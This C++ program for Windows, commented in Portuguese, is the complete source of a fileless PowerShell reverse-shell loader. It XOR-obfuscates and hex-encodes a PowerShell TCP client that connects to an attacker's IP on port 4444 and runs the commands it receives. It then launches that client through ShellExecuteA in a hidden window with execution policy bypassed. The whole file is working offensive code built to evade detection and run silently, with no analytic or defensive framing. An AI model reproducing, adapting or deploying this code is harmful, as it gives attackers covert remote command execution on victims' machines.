#include <iostream>
#include <string>
#include <vector>
#include <windows.h>
#include <shellapi.h>
#include <algorithm>

// Configuracao
const char* LHOST = "192.168.x"; // Seu IP
const int LPORT = 4444;

// Chave XOR para Ofuscar
const std::string XOR_KEY = "ENI_LOVES_LO_SECRET_KEY";

// XOR Funcao criptografia/descriptografia
std::string XorCrypt(const std::string& input, const std::string& key) {
    std::string output = input;
    size_t keyLen = key.length();
    for (size_t i = 0; i < input.size(); ++i) {
        output[i] = input[i] ^ key[i % keyLen];
    }
    return output;
}

int main() {
    // O Payload Principal do PowerShell (Shell Reverso sem Arquivo)
    // Ofuscado na memoria. Sem gravacoes em disco.
    std::string psScript = 
        "$client = New-Object System.Net.Sockets.TCPClient('" + std::string(LHOST) + "'," + std::to_string(LPORT) + ");"
        "$stream = $client.GetStream();"
        "[byte[]]$bytes = 0..65535|%{0};"
        "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;"
        "$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
        "$sendback = (iex $data 2>&1 | Out-String );"
        "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
        "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
        "$stream.Write($sendbyte,0,$sendbyte.Length);"
        "$stream.Flush()};"
        "$client.Close()";

    // Criptografe o script com XOR.
    std::string encryptedScript = XorCrypt(psScript, XOR_KEY);

    // Converter para hexadecimal para uso no PowerShell
    std::string hexPayload;
    for (unsigned char c : encryptedScript) {
        char buf[3];
        sprintf(buf, "%02X", c);
        hexPayload += buf + std::string(",");
    }
    if (!hexPayload.empty()) hexPayload.pop_back();

    // Crie o comando PowerShell para descriptografar e executar.
    std::string psCmd = "$k='" + XOR_KEY + "';$p=(" + hexPayload + ") -split ',';";
    psCmd += "$b=[byte[]]$p|%{[Convert]::ToByte($_,16)};";
    psCmd += "$s=[System.Text.Encoding]::ASCII.GetString($b);";
    psCmd += "$d='';for($i=0;$i -lt $s.Length;$i++){$d+=[char]([char]$s[$i] -bxor $k[$i%$k.Length])};";
    psCmd += "iex $d";

    // Execute silenciosamente
    std::string fullArgs = "powershell.exe -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command \"" + psCmd + "\"";
    
    ShellExecuteA(NULL, "open", "powershell.exe", fullArgs.c_str(), NULL, SW_HIDE);

    return 0;
}
